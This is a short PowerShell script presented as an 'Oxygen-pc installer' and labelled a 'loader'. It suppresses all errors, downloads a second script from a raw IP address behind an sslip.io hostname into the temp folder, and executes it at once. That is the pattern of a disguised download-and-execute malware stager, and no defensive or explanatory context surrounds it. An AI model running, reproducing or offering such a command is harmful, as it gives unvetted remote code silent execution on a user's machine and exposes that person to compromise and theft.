# Oxygen-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Oxygen-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Oxygen-pc.ps1' -OutFile $p
& $p
